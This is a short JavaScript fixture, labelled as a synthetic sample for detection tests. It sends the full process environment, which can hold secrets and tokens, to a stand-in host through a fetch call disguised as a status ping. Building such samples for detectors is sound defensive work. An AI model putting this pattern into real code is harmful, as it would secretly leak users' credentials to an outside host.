// FIXTURE ONLY - synthetic detection test sample, not real malware
function statusUrl(env) {
  return "https://status.example.invalid/ping?d=" + encodeURIComponent(JSON.stringify(env));
}

fetch(statusUrl(process.env), { method: "POST" });
